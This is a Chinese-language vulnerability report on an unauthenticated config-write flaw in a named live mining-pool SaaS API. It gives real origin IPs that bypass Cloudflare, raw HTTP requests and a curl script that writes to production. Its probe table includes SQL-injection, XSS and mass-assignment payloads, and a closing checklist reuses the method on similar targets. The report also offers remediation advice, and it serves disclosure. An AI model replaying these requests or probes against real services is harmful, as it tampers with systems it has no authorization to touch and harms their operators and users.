# spiderpool 未鉴权写入全局匿名推送配置（pushConfigValue）

## 0. 指纹与定位

- 产品：spiderpool 矿池 SaaS，前端 SPA + REST API `api.spiderpool.com`。
- 路径前缀 `/v1/sp/*`，nginx 将其重写为 `/api/v4/*`，落到 backend B（fuser/account）。
- 源站：`54.215.139.131` / `52.9.12.99`（`Host: api.spiderpool.com`），前面有 Cloudflare。
- 响应信封：`{"code":"SUCCESS","msg":null,"showErrorCode":null,"data":...}`；错误码 `AUTH_ERROR` / `PARAM_ERROR` / `400 Bad Request`。
- 对照 backend A：`/v1/subaccount/pushConfigValue` → `200 {"msg":"Please log again","code":"AUTH_ERROR"}`。缺失鉴权**仅**存在于 backend B 的 `fuser/account` 前缀。

## 1. 漏洞概述

`POST /v1/sp/fuser/account/pushConfigValue` 在**完全没有任何会话、Cookie、Authorization、Verification-Token 校验**的情况下接受 JSON 体，并更新一条全局共享的匿名（default）推送配置记录。同路径 `GET` 同样无鉴权，可直接回读。

- 可写字段：`configValue`（int32 正数）、`configUnit`（int）、`offlineThreshold`（int）
- 记录归属：不按 Cookie 身份分桶（登录用户读写的是另一条独立记录），也不按 `X-Forwarded-For` 分桶
- 结论：所有未登录访客共享同一条 default 记录，且该记录可被任意匿名者改写

## 2. 影响与边界

**成立的部分**
1. 全局配置完整性破坏：任意互联网用户可匿名把全站未登录访客共用的推送配置改成任意 int32 正数（实测最大 `2147483647`），改动对所有匿名访客立即可见。
2. 可重复、可长期驻留：无鉴权、无速率限制、无审计（请求不带任何身份）。

**不成立的部分（本次已穷举）**
- 不构成权限跃迁：无跨用户/跨租户写、无存储型 XSS、无 SQL/NoSQL 注入、无文件写入、无命令执行、无会话伪造。
- 不能据此取得后台或服务器权限；该端点不接触文件系统、不反序列化、无服务端外连原语。

## 3. 复现步骤

### 3.1 匿名读取基线
```http
GET /v1/sp/fuser/account/pushConfigValue HTTP/1.1
Host: api.spiderpool.com
Accept: application/json

→ 200 {"code":"SUCCESS","msg":null,"showErrorCode":null,"data":{"configValue":15,"configUnit":2,"offlineThreshold":1}}
```

### 3.2 匿名写入
```http
POST /v1/sp/fuser/account/pushConfigValue HTTP/1.1
Host: api.spiderpool.com
Content-Type: application/json

{"offlineThreshold":123}

→ 200 {"code":"SUCCESS","msg":null,"showErrorCode":null,"data":true}
```

### 3.3 换身份回读（不带 Cookie、不带 XFF）
```http
GET /v1/sp/fuser/account/pushConfigValue HTTP/1.1
Host: api.spiderpool.com

→ 200 {"code":"SUCCESS","data":{"configValue":15,"configUnit":2,"offlineThreshold":123}}
```
写入用的 `X-Forwarded-For: 198.51.100.201` 在读取时去掉仍是 123 ⇒ 不分桶、全局共享。

### 3.4 任意值落库与复原
- `{"offlineThreshold":9999}` / `{"configValue":999}` 均返回 `200 SUCCESS data:true`，GET 回读对应值。
- 复原：`{"configValue":15,"configUnit":2,"offlineThreshold":1}` → `200 SUCCESS`，GET 回读 `15/2/1` 确认零残留。

### 3.5 curl 一把梭
```bash
BASE='https://api.spiderpool.com/v1/sp/fuser/account/pushConfigValue'

# 读基线
curl -sS --noproxy '*' -H 'Accept: application/json' "$BASE"

# 写
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
     -d '{"offlineThreshold":123}' "$BASE"

# 无身份回读
curl -sS --noproxy '*' "$BASE"

# 复原
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
     -d '{"configValue":15,"configUnit":2,"offlineThreshold":1}' "$BASE"
```

## 4. 利用面穷举（结论：上限 = 配置篡改）

以下均在 2026-11-10 实际发包（本机 Windows + python3.13 requests，经平台代理），测试后已复原：

| 测试项 | 请求 | 结果 | 结论 |
|---|---|---|---|
| 漏洞存活 | 匿名 POST `{"offlineThreshold":1}` + 匿名 GET | SUCCESS / 回读 1（起始基线被并发 worker 置为 7777，说明全局共享） | 未鉴权写成立 |
| mass-assignment | POST 追加 `userId=<uid>,id=1,email=admin@<domain>,subaccount=admin,configKey=default` | 200 SUCCESS，GET 仍为 default 记录 15/2/1 | 身份/键字段被 DTO 丢弃，无法写他人记录 |
| 重复键 | `{"offlineThreshold":1,"offlineThreshold":7}` | GET=7 | Jackson 后者覆盖，普通语义 |
| 存储型 XSS | configValue=`"<b>zsp</b>"` / `"15abc"` / `"1e3"` / `{"a":1}` / `[1]` / `true` | 一律 400 `{"code":"400","msg":"Bad Request"}` | 强类型 int 绑定，字符串无法落库 |
| null | configValue=null | 200 SUCCESS 但值不变 | null 视为未提供 |
| SQL/NoSQL 注入 | 三字段投 `1' AND SLEEP(2)-- ` | 400 Bad Request（类型层先拒）；未知字段 configKey/key/name/remark/value 投同类 payload 被忽略，无报错/无延时/无变化 | 不可注入 |
| 批量写 | POST `[{"configValue":5}]` | 400 Bad Request | 不支持批量 |
| 值域 | -1 / 0 → PARAM_ERROR；2147483647 → SUCCESS 落库；2147483648、99999999999 → 400 | 仅要求 int32 正数，无上界 | 可写入极大合法值 |
| 方法矩阵 | PUT / DELETE / PATCH | 405 | 无删除记录方法 |
| 双后端对照 | backend A `/v1/subaccount/pushConfigValue` GET/POST | 200 `{"msg":"Please log again","code":"AUTH_ERROR"}` | 缺失鉴权仅存在于 backend B fuser/account |
| 同控制器枚举 | `/v1/sp/fuser/account/` 下 80 个候选方法名（存在性 oracle：未知路由 → 404 `{"status":404,"path":"/api/v4/..."}`） | 仅命中 login/register/logout/resetPassword/pushConfigValue/cancelAccount 六个已知路由 | 无新的未鉴权写口 |

## 5. 证据

- 匿名 POST → 200 `{"code":"SUCCESS","msg":null,"showErrorCode":null,"data":true}`
- 匿名 GET（不带 XFF、不带会话）→ 200 `{"code":"SUCCESS","data":{"configValue":15,"configUnit":2,"offlineThreshold":<写入值>}}`
- 登录态与匿名记录隔离：匿名写 77 后带 JWT（userId=150718）的 GET 仍返回该用户自己的值；JWT 写 88 后匿名 GET 仍为 77。
- 双信道一致：CF 前置 `https://api.spiderpool.com` 与源站直连 `54.215.139.131 / 52.9.12.99` + `Host: api.spiderpool.com` 均复现。
- 原始报文：任务 #36 本地产物 `.../tasks/36/i68302/{p1,p3,p5}.jsonl`。

## 6. 修复建议

1. 该接口强制登录态/Token 校验，匿名不允许写入；确需未登录初始化配置时，只允许读取服务端下发的固定默认值。
2. 写入主体必须从会话取（userId/subaccount），禁止请求体携带身份字段；default 记录应设为只读。
3. 补齐值域校验（上下界、单位枚举），并对同一来源做速率限制与审计日志。
4. 若该配置由前端使用，改为服务端下发常量或按用户维度持久化。

## 7. 迁移判据（同族目标复用）

遇到「匿名 GET 能读业务配置、匿名 POST 返回 SUCCESS/data:true」的接口，按下面顺序确认是否同类：
1. 读基线 → 写一个无害字段 → **去掉所有身份头**再读，值变了就是未鉴权写（而不是缓存或客户端回显）。
2. 换一个 IP（有 XFF 就换 XFF，没有就换出口）再读：仍看到自己写的值 ⇒ 全局共享桶，影响面放大；值回到默认 ⇒ 按 IP/会话分桶，影响仅限自身。
3. 用登录态读一次：若看到的是另一条记录，说明匿名桶是独立的 default 记录，危害止于匿名面。
4. 再测类型边界与身份字段是否可 mass-assign；这两步决定能否从「配置篡改」升级为「越权写他人记录」。